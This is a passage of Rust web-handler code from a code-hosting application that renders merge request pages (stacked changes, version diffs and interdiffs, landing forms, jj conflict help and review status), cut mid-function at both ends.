        return crate::plain::merge_request(&state, &subject, (&ns, &repo, number(n)?), format)
            .await;
    }
    let message = match q.status.as_deref() {
        Some("saved") => Some("Merge request saved."),
        Some("taken") => Some("You're accountable for it now."),
        Some("disclosed") => Some("The disclosure is saved."),
        Some("offered") => Some("Offered. Nothing changes until they accept."),
        Some("accepted") => Some("You're accountable for it now."),
        Some("declined") => Some("Declined."),
        Some("withdrawn") => Some("Offer withdrawn."),
        Some("restored") => Some("Branch restored."),
        Some("reviewed_after") => Some("Marked as reviewed."),
        Some("reviewers") => Some("Reviewers saved."),
        Some("merged") => Some("Merged."),
        Some("updated") => Some("Branch updated."),
        Some("applied") => Some("Suggestions applied."),
        Some("checkout") => {
            Some("Its branch now shows in your fetches; Check out has the commands.")
        }
        Some("auto_merge") => Some("It merges when it's ready."),
        Some("auto_merge_cancelled") => Some("Merge when ready cancelled."),
        Some("queued") => Some("Added to the merge queue."),
        Some("left_queue") => Some("It left the merge queue."),
        Some("linked") => Some("Linked. The group merges together, in its order."),
        Some("unlinked") => Some("Unlinked: it merges on its own again."),
        Some("group_moved") => Some("Order saved."),
        Some("group_merged") => Some("The group merged."),
        Some("group_partial") => {
            Some("Partially landed: merging stopped. The group says where and why.")
        }
        _ => None,
    };
    let show = match q.show.as_deref() {
        Some("unresolved") => "unresolved",
        Some("mine") => "mine",
        _ => "all",
    };
    mr_page_showing(
        &state,
        ctx,
        &session.subject(),
        (&ns, &repo, number(&n)?),
        message,
        (Vec::new(), None),
        (
            show,
            q.files.as_deref() == Some("unviewed"),
            q.brief_comment,
        ),
    )
    .await
}

/// What revision `rev` did to a change, for its row: a word for its badge
/// and the rest of the sentence. `None` for the first revision, where
/// everything is new, and for unresolved commits, which say so themselves.
fn outcome_text(o: Outcome, rev: i32) -> Option<(&'static str, String)> {
    if rev < 2 {
        return None;
    }
    Some(match o {
        Outcome::New => ("New", format!(" in revision {rev}")),
        Outcome::Unchanged => ("Unchanged", format!(" in revision {rev}: the same patch")),
        Outcome::Updated => ("Updated", format!(" in revision {rev}")),
        Outcome::Returned { removed_in } => (
            "Returned",
            format!(" in revision {rev}, after it was removed in revision {removed_in}"),
        ),
        Outcome::Unresolved => return None,
    })
}

/// A commit with the change it belongs to.
struct ChangeRow {
    commit: CommitRow,
    /// The commit's statuses in one: tone and words ("2 passed").
    checks: Option<(&'static str, String)>,
    /// Its change's review in a tone and words, as in the stack column.
    review: Option<(&'static str, String)>,
    entry: Option<StackEntry>,
    /// What this revision did to its change: the badge's word and the rest
    /// of the sentence ("Updated", " in revision 3").
    outcome: Option<(&'static str, String)>,
    /// What the commit can be rebound to: (value, label); `""` is a new
    /// change.
    options: Vec<(String, String)>,
    /// Its change's page, or the commit's without a change.
    href: String,
}

impl ChangeRow {
    /// Its change's ID, if it has one.
    fn change_id(&self) -> Option<&str> {
        self.entry.as_ref().and_then(|e| e.display_id.as_deref())
    }

    /// Its commit's change is unresolved: the form that resolves it stays
    /// open.
    fn unresolved(&self) -> bool {
        self.entry
            .as_ref()
            .is_some_and(|e| e.binding == "unresolved")
    }

    /// Its mark in the graph: a change, or a commit tracked as none.
    fn mark(&self) -> &'static str {
        if self.change_id().is_some() {
            "change"
        } else {
            "commit"
        }
    }
}

#[derive(Template)]
#[template(path = "repo/merge_request_stack.html")]
struct StackPage {
    ctx: PageCtx,
    header: RepoHeader,
    h: MrHeading,
    rows: Vec<ChangeRow>,
    removed: Vec<RemovedChange>,
    /// The revision can only be reviewed as a whole.
    whole: bool,
    blocked: bool,
    message: Option<&'static str>,
    errors: Vec<FieldError>,
}

fn short(id: &str) -> &str {
    id.get(..8).unwrap_or(id)
}

async fn stack_page(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    (ns, repo, n): (&str, &str, i32),
    message: Option<&'static str>,
    errors: Vec<FieldError>,
) -> Result<Response, AppError> {
    let (a, m) = state.services.mr(subject, ns, repo, n).await?;
    let commits = commit_rows(
        state,
        subject,
        a.repo.id,
        &state.services.mr_commits(&m).await?,
    )
    .await?;
    let stack = state.services.mr_stack(&m).await?;
    let can = m.state == "open" && slath_service::Services::can_rebind(subject, &a, &m);
    let oids: Vec<String> = commits.iter().map(|c| c.oid.clone()).collect();
    let statuses = state.services.statuses_of_commits(m.repo_id, &oids).await?;
    let verdicts = state.services.mr_change_verdicts(&a, &m).await?;
    let rows = commits
        .into_iter()
        .map(|c| {
            let entry = stack
                .entries
                .iter()
                .find(|e| e.commit_oid == c.oid)
                .cloned();
            let options = match &entry {
                Some(e) if can && e.binding == "unresolved" => e
                    .candidates
                    .iter()
                    .map(|d| (d.clone(), format!("Continue {}", short(d))))
                    .chain([(String::new(), "Start a new change".to_owned())])
                    .collect(),
                Some(e) if can && e.earlier_versions > 0 => {
                    vec![(String::new(), "Split into a new change".to_owned())]
                }
                Some(_) if can => stack
                    .removed
                    .iter()
                    .map(|d| {
                        let d = &d.display_id;
                        (d.clone(), format!("Continue {}", short(d)))
                    })
                    .collect(),
                _ => Vec::new(),
            };
            let checks = statuses.get(&c.oid).and_then(|list| {
                let list: Vec<_> = list
                    .iter()
                    .filter(|s| slath_service::statuses::has_verdict(s))
                    .collect();
                if list.is_empty() {
                    return None;
                }
                let failing = list
                    .iter()
                    .filter(|s| matches!(s.state.as_str(), "failure" | "error"))
                    .count();
                let pending = list.iter().filter(|s| s.state == "pending").count();
                Some(if failing > 0 {
                    (
                        "blocking",
                        format!("{failing} of {} checks failing", list.len()),
                    )
                } else if pending > 0 {
                    (
                        "waiting",
                        format!("{pending} of {} checks running", list.len()),
                    )
                } else {
                    ("done", format!("{} checks passed", list.len()))
                })
            });
            let review = entry
                .as_ref()
                .and_then(|e| e.display_id.as_deref())
                .filter(|_| {
                    entry.as_ref().and_then(|e| e.change_state.as_deref()) != Some("merged")
                })
                .map(|id| review_of(verdicts.iter().find(|v| v.display_id == id)));
            let href = match entry.as_ref().and_then(|e| e.display_id.as_deref()) {
                Some(id) => mr_url(
                    &a.repo.namespace,
                    &a.repo.name,
                    m.number,
                    &format!("/changes/{id}"),
                ),
                None => format!("/{}/{}/commit/{}", a.repo.namespace, a.repo.name, c.oid),
            };
            ChangeRow {
                checks,
                review,
                href,
                commit: c,
                outcome: entry
                    .as_ref()
                    .and_then(|e| outcome_text(e.outcome, m.revisions)),
                entry,
                options,
            }
        })
        .collect();
    let status = if errors.is_empty() {
        StatusCode::OK
    } else {
        StatusCode::UNPROCESSABLE_ENTITY
    };
    let mut res = render(&StackPage {
        header: RepoHeader::load(state, &a, subject, TAB).await,
        whole: stack.entries.is_empty() && m.revisions > 0,
        blocked: stack.blocks_merge(),
        removed: stack.removed,
        h: heading(state, subject, &a, m).await?,
        rows,
        message,
        errors,
        ctx,
    });
    *res.status_mut() = status;
    Ok(res)
}

/// Query keys only the diff of the files takes: links to the files from
/// before it moved from `…/changes` to `…/files`.
const FILES_KEYS: [&str; 5] = ["since", "view", "w", "file", "comment"];

/// The stack (the Changes tab). A query for the diff of the files (an
/// older link from when that page was here) goes on to `…/files`.
async fn stack(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Query(q): Query<StatusQuery>,
    RawQuery(raw): RawQuery,
) -> Result<Response, AppError> {
    let raw = raw.unwrap_or_default();
    let for_files = raw.split('&').any(|kv| {
        let key = kv.split('=').next().unwrap_or("");
        FILES_KEYS.contains(&key)
    });
    if for_files {
        return moved(
            &state,
            &session.subject(),
            (&ns, &repo, &n),
            &format!("/files?{raw}"),
        )
        .await;
    }
    let message = match q.status.as_deref() {
        Some("rebound") => Some("Saved. The next push keeps this choice."),
        Some("landed") => {
            Some("Landed. The rest of the stack is a new revision on the new target.")
        }
        _ => None,
    };
    stack_page(
        &state,
        ctx,
        &session.subject(),
        (&ns, &repo, number(&n)?),
        message,
        Vec::new(),
    )
    .await
}

/// The Commits tab's old address: the stack is the Changes tab now.
async fn old_commits(
    State(state): State<AppState>,
    session: MaybeSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    RawQuery(raw): RawQuery,
) -> Result<Response, AppError> {
    let rest = match raw {
        Some(q) if !q.is_empty() => format!("/changes?{q}"),
        _ => "/changes".to_owned(),
    };
    moved(&state, &session.subject(), (&ns, &repo, &n), &rest).await
}

/// A permanent redirect to `rest` of a merge request the subject can
/// see; otherwise not found, as for the page itself.
async fn moved(
    state: &AppState,
    subject: &Subject,
    (ns, repo, n): (&str, &str, &str),
    rest: &str,
) -> Result<Response, AppError> {
    let (_, m) = state.services.mr(subject, ns, repo, number(n)?).await?;
    Ok(Redirect::permanent(&mr_url(ns, repo, m.number, rest)).into_response())
}

#[derive(Deserialize)]
struct BindForm {
    #[serde(default)]
    change: String,
}

async fn bind(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, pos)): Path<(String, String, String, String)>,
    Form(f): Form<BindForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let pos: i32 = pos.parse().map_err(|_| AppError::not_found())?;
    let to = if f.change.is_empty() {
        Rebind::New
    } else {
        Rebind::Change(f.change)
    };
    match state
        .services
        .rebind_change(&s.subject, (&ns, &repo, n), pos, &to)
        .await
    {
        Ok(()) => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, "/changes?status=rebound")).into_response())
        }
        Err(ServiceError::Invalid(errors)) => {
            stack_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Template)]
#[template(path = "repo/merge_request_files.html")]
struct FilesPage {
    ctx: PageCtx,
    header: RepoHeader,
    h: MrHeading,
    diff: DiffView,
    too_big: bool,
    /// Showing what changed since this revision.
    since: Option<i32>,
    current: i32,
}

#[derive(Deserialize, Default)]
struct FilesQuery {
    since: Option<i32>,
}

async fn files(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    hx: super::HxRequest,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Query(q): Query<FilesQuery>,
    Query(dq): Query<DiffQuery>,
) -> Result<Response, AppError> {
    let subject = session.subject();
    let (a, m) = state.services.mr(&subject, &ns, &repo, number(&n)?).await?;
    let raw = state
        .services
        .mr_diff(&m, q.since, dq.git_options(&ctx))
        .await?;
    let href = match q.since {
        Some(k) => mr_url(&ns, &repo, m.number, &format!("/files?since={k}")),
        None => mr_url(&ns, &repo, m.number, "/files"),
    };
    let (mut diff, too_big) = match raw {
        Some((raw, cut, head)) => {
            let origin = super::diff::Source {
                runner: &state.runner,
                git_dir: &state.services.repo_path(m.repo_id),
                head: &head,
            };
            let diff = super::diff::show(&state, origin, &raw, &dq, &ctx, href).await?;
            (diff, cut)
        }
        None if q.since.is_some() => return Err(AppError::not_found()),
        None => (super::diff::DiffView::empty(&state, &dq, &ctx, href), false),
    };
    diff.fold_by_class(&state.services.repo_folds(&a).await?, dq.file);
    if q.since.is_none() {
        // The merge request's brief claims what its items cover; the
        // other changed hunks say so.
        let brief = state
            .services
            .mr_revision_briefs(&m, Some(m.revisions), 1)
            .await?;
        if let Some(c) = brief.first().and_then(|b| b.coverage.as_ref()) {
            super::change_briefs::mark_unbriefed(c, &mut diff);
        }
    }
    if q.since.is_none() && m.state == "open" {
        attach_review(&state, &subject, &a, &m, &mut diff, &dq, None).await?;
    }
    let page = FilesPage {
        header: RepoHeader::load(&state, &a, &subject, TAB).await,
        current: m.revisions,
        h: heading(&state, &subject, &a, m).await?,
        diff,
        too_big,
        since: q.since,
        ctx,
    };
    super::diff::respond(&state, hx, &page.ctx, &page.diff, &page).await
}

#[derive(Template)]
#[template(path = "repo/merge_request_change.html")]
struct ChangePage {
    ctx: PageCtx,
    header: RepoHeader,
    h: MrHeading,
    /// The Facts panel of the shown version's own diff.
    facts: Option<super::facts::Panel>,
    change: ChangeInfo,
    /// The versions, oldest first, with what the list shows of each.
    rows: Vec<VersionRow>,
    /// The current revision's changes, bottom first; empty for a stack
    /// of one change, which needs no list.
    stack: Vec<StackRow>,
    /// Changes not in the current revision.
    removed: Vec<RemovedChange>,
    /// The revision that removed the shown change, if it's removed.
    removed_in: Option<i32>,
    /// This change's position in the current stack and the stack's size;
    /// `None` without a stack column or when it isn't in the stack.
    change_pos: Option<(usize, usize)>,
    /// The changes below and above this one in the current revision.
    prev_change: Option<String>,
    next_change: Option<String>,
    /// The versions before and after the shown one.
    prev_version: Option<String>,
    next_version: Option<String>,
    /// The change's history from the ledger, oldest first.
    history: Vec<(Time, String)>,
    /// The version shown (or compared to).
    shown: VersionInfo,
    /// The version compared from, for an interdiff.
    from: Option<VersionInfo>,
    /// `exact`, `patches`, `tree`, or empty for a plain version diff.
    kind: &'static str,
    /// The diff, unless the comparison is a range-diff.
    diff: Option<DiffView>,
    /// `git range-diff` output.
    text: Option<String>,
    too_big: bool,
    /// The same comparison the other way (patches or tree).
    other_href: Option<String>,
    /// The compared patches read the same, but lines are in another place.
    moved: bool,
    /// For an interdiff whose versions' descriptions differ: their lines,
    /// each marked same, removed, or added; `Err` past the lines compared.
    description: Option<Result<Vec<DescriptionLine>, ()>>,
    /// The shown version's brief, or how two versions' briefs differ.
    brief: super::change_briefs::BriefParts,
    base: String,
    /// The shown version holds a conflict jj recorded.
    conflict: Option<ConflictView>,
    /// "Land up to here", when the changes up to this one can land.
    land: Option<LandForm>,
    /// Agents' context records bound to this change.
    context: Vec<super::context_records::RecordRow>,
    /// AI involvement in the shown version, when it's the current one.
    involvement: Option<super::involvement::Panel>,
    /// The latest statuses of the shown version's commit.
    statuses: Vec<super::StatusRow>,
    /// The shown version is the change's current one: the latest, of a
    /// change still in the stack. Statuses of any other version are
    /// history and must not read as the change's checks now.
    shown_current: bool,
}

/// A line of a change's description, compared with another version's.
pub struct DescriptionLine {
    /// `same`, `removed`, or `added`.
    pub kind: &'static str,
    pub text: String,
}

/// How two versions' descriptions differ, if they do.
pub(super) fn description_diff(old: &str, new: &str) -> Option<Result<Vec<DescriptionLine>, ()>> {
    use slath_markup::intraline::LineChange;
    let (old, new) = (old.trim_end(), new.trim_end());
    if old == new {
        return None;
    }
    Some(
        slath_markup::intraline::diff_lines(old, new)
            .map(|lines| {
                lines
                    .into_iter()
                    .map(|(c, text)| DescriptionLine {
                        kind: match c {
                            LineChange::Same => "same",
                            LineChange::Removed => "removed",
                            LineChange::Added => "added",
                        },
                        text: slath_markup::reveal_hidden(text).into_owned(),
                    })
                    .collect()
            })
            .ok_or(()),
    )
}

/// Landing the changes of a stack up to the shown one.
struct LandForm {
    /// The repository's strategies that can land them, its default first.
    strategies: Vec<(String, &'static str)>,
    head: String,
    /// The short IDs of the changes that land, bottom first.
    changes: Vec<String>,
    /// How many changes the stack has.
    of: usize,
}

/// What a change page says about a conflict jj recorded in the shown
/// version.
struct ConflictView {
    /// The version is in the current revision, so it blocks merging.
    current: bool,
    /// The lowest change of the stack with a conflict, when that's another
    /// change below this one: its short display ID and page.
    below: Option<(String, String)>,
    /// Commands (Git, jj) resolving the lowest conflict, while the merge
    /// request is open.
    commands: Option<(String, String)>,
}

/// One version in a change's list of versions.
struct VersionRow {
    v: VersionInfo,
    /// Its commit's author and patch size, if Git could read it.
    stat: Option<VersionStat>,
    /// Comments in threads on this version's own diff.
    comments: usize,
    checks: Option<Checks>,
    /// How it was bound, from the ledger.
    matched: String,
}

/// One change in the stack column.
struct StackRow {
    display_id: String,
    subject: String,
    href: String,
    /// The change shown on the page.
    current: bool,
    /// What sets it apart in this revision, as a badge: landed, new, or
    /// returned; its word and the rest of the sentence ("in revision 3").
    badge: Option<(&'static str, String)>,
    /// What blocks it, in words: unresolved, or a conflict jj recorded.
    problems: Vec<&'static str>,
    /// Its review in a tone and words: approved, changes requested, or not
    /// reviewed yet; `None` once it has landed or without a change ID.
    review: Option<(&'static str, String)>,
    checks: Option<Checks>,
}

struct VersionStat {
    author: String,
    author_account: String,
    time: Time,
    files: usize,
    added: usize,
    removed: usize,
}

impl ChangePage {
    fn version_href(&self, v: &VersionInfo) -> String {
        format!("{}?rev={}", self.base, v.revision)
    }

    /// The version the picker compares from: the one compared now, else
    /// the one before the shown version.
    fn picker_from(&self) -> i32 {
        if let Some(f) = &self.from {
            return f.revision;
        }
        let i = self
            .change
            .versions
            .iter()
            .position(|v| v.revision == self.shown.revision)
            .unwrap_or(0);
        self.change
            .versions
            .get(i.saturating_sub(1))
            .map_or(self.shown.revision, |v| v.revision)
    }

    fn compare_href(&self, v: &VersionInfo) -> String {
        format!(
            "{}?from={}&rev={}",
            self.base, v.revision, self.shown.revision
        )
    }
}

/// How a binding entry reads ("by its jj ID", "by similar content").
fn binding_text(e: &slath_db::mr_ledger::Entry) -> String {
    let who = e.actor.clone().unwrap_or_else(|| "someone".to_owned());
    let by = e
        .detail
        .get("by")
        .and_then(serde_json::Value::as_str)
        .unwrap_or("");
    match (e.state.as_deref(), e.reason.as_deref()) {
        (Some("new"), Some("split")) => format!("split off into a new change by {who}"),
        (Some("new"), Some("resolved")) => format!("made a new change by {who}"),
        (Some("new"), _) => "first version".to_owned(),
        (Some("confirmed"), Some("join")) => format!("attached to this change by {who}"),
        (Some("confirmed"), Some("resolved")) => format!("chosen for this change by {who}"),
        (Some("confirmed"), Some("patch")) => "matched by its patch".to_owned(),
        (Some("confirmed"), _) if by.starts_with("gerrit:") => {
            "matched by its Change-Id trailer".to_owned()
        }
        (Some("confirmed"), _) => "matched by its change ID".to_owned(),
        (Some("inferred"), _) => {
            "matched by similar content (inferred: earlier approvals don't carry over)".to_owned()
        }
        (Some("unresolved"), _) => "unresolved: its IDs name more than one change".to_owned(),
        _ => "recorded".to_owned(),
    }
}

#[derive(Deserialize, Default)]
struct ChangeQuery {
    /// The revision whose version is shown.
    rev: Option<i32>,
    /// Compare with the version in this revision.
    from: Option<i32>,
    /// `1`: a tree diff instead of the diff of patches.
    tree: Option<String>,
    /// Opens the comment form under this field of the brief.
    brief_comment: Option<String>,
}

async fn change(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    hx: super::HxRequest,
    Path((ns, repo, n, id)): Path<(String, String, String, String)>,
    Query(q): Query<ChangeQuery>,
    Query(dq): Query<DiffQuery>,
) -> Result<Response, AppError> {
    let subject = session.subject();
    let (a, m) = state.services.mr(&subject, &ns, &repo, number(&n)?).await?;
    let change = state.services.mr_change(&m, &id).await?;
    let pick = |rev: Option<i32>| match rev {
        Some(r) => change.versions.iter().find(|v| v.revision == r).cloned(),
        None => change.versions.last().cloned(),
    };
    let shown = pick(q.rev).ok_or_else(AppError::not_found)?;
    let from = match q.from {
        Some(_) => Some(pick(q.from).ok_or_else(AppError::not_found)?),
        None => None,
    }
    // The version picker can name the shown version twice: its own diff.
    .filter(|f| f.revision != shown.revision);
    let base = mr_url(
        &ns,
        &repo,
        m.number,
        &format!("/changes/{}", change.display_id),
    );
    let dir = state.services.repo_path(m.repo_id);
    let tree = q.tree.as_deref() == Some("1");
    let mut href = format!("{base}?rev={}", shown.revision);
    let mut moved = false;
    let (kind, raw, text, too_big, other_href) = match &from {
        None => {
            let (raw, cut) = state
                .services
                .mr_version_diff(&m, &shown, dq.git_options(&ctx))
                .await?;
            ("", Some(raw), None, cut, None)
        }
        Some(f) => {
            href.push_str(&format!("&from={}", f.revision));
            let pair = format!("{base}?from={}&rev={}", f.revision, shown.revision);
            match state
                .services
                .mr_version_interdiff(&m, f, &shown, tree, dq.git_options(&ctx))
                .await?
            {
                Interdiff::Exact(raw, cut) => ("exact", Some(raw), None, cut, None),
                Interdiff::Tree(raw, cut) => {
                    href.push_str("&tree=1");
                    ("tree", Some(raw), None, cut, Some(pair))
                }
                Interdiff::Patches { out, cut, moved: m } => {
                    moved = m;
                    (
                        "patches",
                        None,
                        Some(
                            slath_markup::reveal_hidden(&String::from_utf8_lossy(&out))
                                .into_owned(),
                        ),
                        cut,
                        Some(format!("{pair}&tree=1")),
                    )
                }
            }
        }
    };
    let brief = super::change_briefs::parts(
        &state,
        &m,
        (&ns, &repo, &change.display_id),
        (
            &shown.commit_oid,
            from.as_ref().map(|f| f.commit_oid.as_str()),
            change.versions.last().map(|v| v.commit_oid.as_str()),
        ),
        &super::change_briefs::Viewer {
            subject: &subject,
            write: slath_service::Services::may_write_brief(&subject, &a, &m),
            comment: matches!(subject, Subject::User { .. })
                && a.can(&subject, slath_core::authz::Action::MrComment),
            open: q.brief_comment.as_deref().and_then(|x| x.parse().ok()),
            remove: super::change_briefs::Removal::of(&subject, &a),
        },
    )
    .await?;
    let description = match &from {
        Some(f) => {
            let (old, new) = state
                .services
                .mr_version_descriptions(&m, f, &shown)
                .await?;
            description_diff(&old, &new)
        }
        None => None,
    };
    let diff = match raw {
        Some(raw) => {
            let head = slath_git::ObjectId::parse(&shown.commit_oid)
                .map_err(|e| AppError::internal(&e))?;
            let origin = super::diff::Source {
                runner: &state.runner,
                git_dir: &dir,
                head: &head,
            };
            let mut d = super::diff::show(&state, origin, &raw, &dq, &ctx, href).await?;
            d.fold_by_class(&state.services.repo_folds(&a).await?, dq.file);
            if from.is_none() && m.state == "open" && shown.revision == m.revisions {
                attach_review(
                    &state,
                    &subject,
                    &a,
                    &m,
                    &mut d,
                    &dq,
                    Some(&shown.commit_oid),
                )
                .await?;
            }
            Some(d)
        }
        None => None,
    };
    let mut brief = brief;
    let mut diff = diff;
    if let Some(d) = &mut diff {
        brief.link(d);
    }
    let ledger = state.services.mr_ledger(&m).await?;
    let mine: Vec<&slath_db::mr_ledger::Entry> = ledger
        .iter()
        .filter(|e| e.change_id.as_deref() == Some(change.display_id.as_str()))
        .collect();
    let rows = version_rows(&state, &subject, &a, &m, &change, &mine).await?;
    let (stack, removed) = stack_rows(&state, &a, &m, &change.display_id).await?;
    let conflict = if shown.conflicted {
        Some(conflict_view(&state, &m, &base, &change.display_id, &shown).await?)
    } else {
        None
    };
    let removed_in = removed
        .iter()
        .find(|r| r.display_id == change.display_id)
        .map(|r| r.removed_in);
    let at = stack.iter().position(|r| r.current);
    let neighbour = |d: isize| {
        at.and_then(|i| i.checked_add_signed(d))
            .and_then(|i| stack.get(i))
            .map(|r| r.href.clone())
    };
    let (prev_change, next_change) = (neighbour(-1), neighbour(1));
    let change_pos = at.map(|i| (i + 1, stack.len()));
    let h = heading(&state, &subject, &a, m.clone()).await?;
    let land = if from.is_none()
        && h.queue.is_none()
        && shown.revision == m.revisions
        && at.is_some_and(|i| i + 1 < stack.len())
    {
        land_form(&state, &subject, &a, &m, &change.display_id, stack.len()).await?
    } else {
        None
    };
    let vi = change
        .versions
        .iter()
        .position(|v| v.revision == shown.revision)
        .unwrap_or(0);
    let version_at = |i: Option<usize>| {
        i.and_then(|i| change.versions.get(i))
            .map(|v| format!("{base}?rev={}", v.revision))
    };
    let (prev_version, next_version) = (version_at(vi.checked_sub(1)), version_at(Some(vi + 1)));
    let history = mine
        .iter()
        .map(|e| {
            let rev = e
                .revision_seq
                .map(|r| format!("Revision {r}: "))
                .unwrap_or_default();
            let text = match e.kind.as_str() {
                "binding" => binding_text(e),
                "signature_removed" => {
                    "its signature was removed when the merge rewrote it".to_owned()
                }
                k => k.replace('_', " "),
            };
            (e.created_at.into(), format!("{rev}{text}"))
        })
        .collect();
    let statuses = state
        .services
        .statuses_of_commits(m.repo_id, std::slice::from_ref(&shown.commit_oid))
        .await?
        .remove(&shown.commit_oid)
        .unwrap_or_default();
    let statuses = super::StatusRow::all(&a.repo, statuses);
    let shown_current = change.state != "removed"
        && change
            .versions
            .last()
            .is_some_and(|v| v.revision == shown.revision);
    let context = super::context_records::panel(
        &state,
        &subject,
        &a,
        (m.id, m.number),
        Some(&change.display_id),
    )
    .await?;
    let facts = Some(super::facts::panel(
        &state
            .services
            .mr_facts(
                &subject,
                (&a.repo.namespace, &a.repo.name, m.number),
                Some(shown.revision),
                Some(&shown.commit_oid),
            )
            .await?,
    ));
    let involvement = if shown_current {
        super::involvement::load(&state, &subject, &a, &m, Some(&shown.commit_oid)).await?
    } else {
        None
    };
    let page = ChangePage {
        context,
        involvement,
        facts,
        header: RepoHeader::load(&state, &a, &subject, TAB).await,
        h,
        rows,
        statuses,
        shown_current,
        stack,
        removed,
        removed_in,
        change_pos,
        prev_change,
        next_change,
        prev_version,
        next_version,
        history,
        change,
        shown,
        from,
        kind,
        diff,
        text,
        too_big,
        other_href,
        moved,
        description,
        brief,
        base,
        conflict,
        land,
        ctx,
    };
    match &page.diff {
        Some(d) => super::diff::respond(&state, hx, &page.ctx, d, &page).await,
        None => Ok(render(&page)),
    }
}

/// "Land up to here" for the change `id` of an open merge request, when
/// the viewer may merge and the changes up to it meet their requirements.
/// Rebase and squash rewrite the rest of the branch, so only people who
/// may update the branch get them.
async fn land_form(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: &MergeRequest,
    id: &str,
    of: usize,
) -> Result<Option<LandForm>, AppError> {
    if m.state != "open"
        || !a.can(subject, Action::MrMerge)
        || !matches!(subject, Subject::User { .. })
        // Linked merge requests land only with their group.
        || state.services.mr_is_linked(m).await?
    {
        return Ok(None);
    }
    let Some(p) = state.services.mr_prefix(m, id).await? else {
        return Ok(None);
    };
    if !state
        .services
        .mr_mergeability_upto(a, m, Some(&p))
        .await?
        .mergeable
    {
        return Ok(None);
    }
    let rewrite = state.services.may_update_branch(subject, a, m).await;
    let (allowed, default) = state.services.mr_merge_settings(a).await?;
    let mut strategies: Vec<(String, &'static str)> = allowed
        .iter()
        .filter(|x| rewrite || !matches!(x.as_str(), "rebase" | "squash"))
        .map(|x| (x.clone(), strategy_label(x)))
        .collect();
    if strategies.is_empty() {
        return Ok(None);
    }
    strategies.sort_by_key(|(x, _)| *x != default);
    Ok(Some(LandForm {
        strategies,
        head: m.head_oid.clone().unwrap_or_default(),
        changes: p
            .changes
            .iter()
            .map(|d| d.chars().take(8).collect())
            .collect(),
        of,
    }))
}

/// What the page of `shown` (a version of the change `id` with a conflict)
/// says about it: whether it blocks merging, the lowest change with a
/// conflict below it (jj's conflicts carry over to the changes above, so
/// resolving that one often resolves this one too), and the commands that
/// resolve the lowest.
async fn conflict_view(
    state: &AppState,
    m: &MergeRequest,
    base: &str,
    id: &str,
    shown: &VersionInfo,
) -> Result<ConflictView, AppError> {
    let current = m.revisions == shown.revision;
    if !current {
        return Ok(ConflictView {
            current,
            below: None,
            commands: None,
        });
    }
    let stack = state.services.mr_stack(m).await?;
    let lowest = stack
        .entries
        .iter()
        .filter(|e| e.conflicted)
        .min_by_key(|e| e.position);
    let below = lowest
        .and_then(|e| e.display_id.as_deref())
        .filter(|d| *d != id)
        .map(|d| {
            let page = match base.rsplit_once('/') {
                Some((changes, _)) => format!("{changes}/{d}"),
                None => d.to_owned(),
            };
            (d.chars().take(8).collect(), page)
        });
    let commands = (m.state == "open").then(|| {
        let (change, commit) = match lowest {
            Some(e) => (
                e.display_id.clone().unwrap_or_default(),
                e.commit_oid.clone(),
            ),
            None => (id.to_owned(), shown.commit_oid.clone()),
        };
        slath_service::merge::jj_conflict_commands(
            &shell_quote(&m.source_branch()),
            &shell_quote(&m.target_branch),
            &change,
            &commit.chars().take(12).collect::<String>(),
        )
    });
    Ok(ConflictView {
        current,
        below,
        commands,
    })
}

/// The stack column of a change page: the current revision's changes,
/// bottom first, with their state, verdicts, and checks, and the changes
/// it no longer has. No rows for a revision of one change (or reviewed as
/// a whole) without removed changes: there's nothing to move between.
async fn stack_rows(
    state: &AppState,
    a: &RepoAccess,
    m: &MergeRequest,
    shown: &str,
) -> Result<(Vec<StackRow>, Vec<RemovedChange>), AppError> {
    let stack = state.services.mr_stack(m).await?;
    if stack.entries.len() + stack.removed.len() < 2 {
        return Ok((Vec::new(), stack.removed));
    }
    let subjects: std::collections::HashMap<String, String> = state
        .services
        .mr_commits(m)
        .await?
        .into_iter()
        .map(|c| {
            (
                c.oid.as_str().to_owned(),
                slath_markup::reveal_hidden(&c.subject).into_owned(),
            )
        })
        .collect();
    let verdicts = state.services.mr_change_verdicts(a, m).await?;
    let oids: Vec<String> = stack.entries.iter().map(|e| e.commit_oid.clone()).collect();
    let statuses = state.services.statuses_of_commits(m.repo_id, &oids).await?;
    let base = mr_url(&a.repo.namespace, &a.repo.name, m.number, "");
    let rows = stack
        .entries
        .iter()
        .map(|e| {
            let id = e.display_id.clone().unwrap_or_default();
            let landed = e.change_state.as_deref() == Some("merged");
            let badge = if landed {
                Some(("Landed", String::new()))
            } else if m.revisions > 1 {
                let rest = format!(" in revision {}", m.revisions);
                match e.outcome {
                    Outcome::New => Some(("New", rest)),
                    Outcome::Returned { .. } => Some(("Returned", rest)),
                    _ => None,
                }
            } else {
                None
            };
            let mut problems = Vec::new();
            if e.binding == "unresolved" {
                problems.push("Unresolved");
            }
            if e.conflicted {
                problems.push("Conflict recorded by jj");
            }
            let review = (!landed && !id.is_empty())
                .then(|| review_of(verdicts.iter().find(|v| v.display_id == id)));
            StackRow {
                subject: subjects.get(&e.commit_oid).cloned().unwrap_or_default(),
                href: if id.is_empty() {
                    format!("{base}/changes")
                } else {
                    format!("{base}/changes/{id}")
                },
                current: !id.is_empty() && id == shown,
                display_id: id,
                badge,
                problems,
                review,
                checks: statuses.get(&e.commit_oid).and_then(|s| checks_summary(s)),
            }
        })
        .collect();
    Ok((rows, stack.removed))
}

/// A change's review in a tone and words, from its verdicts that count:
/// changes requested, approved, or not reviewed yet.
fn review_of(v: Option<&slath_service::mr_reviews::ChangeVerdicts>) -> (&'static str, String) {
    match v {
        Some(v) if !v.blockers.is_empty() => (
            "blocking",
            format!("Changes requested by {}", v.blockers.join(", ")),
        ),
        Some(v) if !v.approvers.is_empty() => {
            ("done", format!("Approved by {}", v.approvers.join(", ")))
        }
